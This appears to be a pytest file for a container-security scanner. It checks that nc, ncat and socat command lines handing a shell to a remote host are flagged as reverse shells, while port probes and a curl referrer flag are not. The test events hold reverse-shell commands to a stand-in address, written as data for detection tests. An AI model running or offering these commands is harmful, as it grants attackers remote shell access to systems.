"""A network tool handed a shell is not an ordinary client (G571).

``nc -e /bin/sh``, ``ncat --exec /bin/bash`` and ``socat … EXEC:/bin/sh`` are a reverse shell. In an image that
contains a shell they were listed as a network tool and the workload stayed contained: the tool finding decides
only in a read-only or shell-less image. The same command line under a Falco rule of the operator's own, at Notice,
was a note.

``nc -zv``, ``curl``, and ``socat`` with no EXEC or SYSTEM address are the same programs doing a harmless job.
"""

from __future__ import annotations

from typing import Any

from tests.test_containment_process_drift import _docs, _exec, _kinds
from tests.test_containment_process_drift import _run as _processes
from tests.test_containment_process_drift import _web as _workload
from tests.test_containment_sensors import _falco, _run, _web

Doc = dict[str, Any]


def _notice(**fields: Any) -> Doc:
    event = _falco("Notice", rule="ops: netcat")
    event["output_fields"] |= {"evt.type": "execve", "proc.tty": 0, **fields}
    return event


def test_nc_handed_a_shell_at_notice_is_not_a_pass() -> None:
    event = _notice(
        **{"proc.name": "nc", "proc.exepath": "/usr/bin/nc", "proc.cmdline": "nc -e /bin/sh 203.0.113.5 4444"}
    )
    web = _web(_run([event]))
    assert web["objectives"]["RC-1"] == "undetermined"
    assert "hands a shell" in " ".join(web["reasons"])


def test_ncat_exec_and_socat_exec_are_the_same() -> None:
    ncat = _notice(
        **{
            "proc.name": "ncat",
            "proc.exepath": "/usr/bin/ncat",
            "proc.cmdline": "ncat --exec /bin/bash 203.0.113.5 4444",
        }
    )
    socat = _notice(
        **{
            "proc.name": "socat",
            "proc.exepath": "/usr/bin/socat",
            "proc.cmdline": "socat TCP:203.0.113.5:4444 EXEC:/bin/sh",
        }
    )
    assert _web(_run([ncat]))["verdict"] != "contained"
    assert _web(_run([socat]))["verdict"] != "contained"


def test_the_negative_control_nc_probing_a_port_stays_a_note() -> None:
    event = _notice(**{"proc.name": "nc", "proc.exepath": "/usr/bin/nc", "proc.cmdline": "nc -zv 10.1.2.3 443"})
    assert _web(_run([event]))["verdict"] == "contained"


def test_the_negative_control_curl_with_an_e_flag_is_not_nc() -> None:
    """curl's ``-e`` is a referrer, not an executed shell."""
    event = _notice(
        **{"proc.name": "curl", "proc.exepath": "/usr/bin/curl", "proc.cmdline": "curl -e https://example.invalid /"}
    )
    assert _web(_run([event]))["verdict"] == "contained"


def test_the_negative_control_socat_without_exec_stays_a_note() -> None:
    event = _notice(
        **{"proc.name": "socat", "proc.exepath": "/usr/bin/socat", "proc.cmdline": "socat STDIN TCP:10.1.2.3:80"}
    )
    assert _web(_run([event]))["verdict"] == "contained"


def test_nc_in_an_ordinary_container_decides_when_it_is_handed_a_shell() -> None:
    report = _processes([_exec("/usr/bin/nc", args="-e /bin/sh 203.0.113.5 4444")], _docs("example.invalid/app:1"))
    assert _kinds(report, deciding=True) == ["handed-shell"]
    assert _workload(report)["verdict"] != "contained"


def test_the_same_nc_probing_a_port_changes_nothing() -> None:
    report = _processes([_exec("/usr/bin/nc", args="-zv 10.1.2.3 443")], _docs("example.invalid/app:1"))
    assert _kinds(report, deciding=True) == []
    assert _workload(report)["verdict"] == "contained"


def test_socat_system_with_a_shell_decides() -> None:
    report = _processes(
        [_exec("/usr/bin/socat", args="TCP-LISTEN:9 SYSTEM:/bin/sh")],
        _docs("example.invalid/app:1"),
    )
    assert "handed-shell" in _kinds(report, deciding=True)
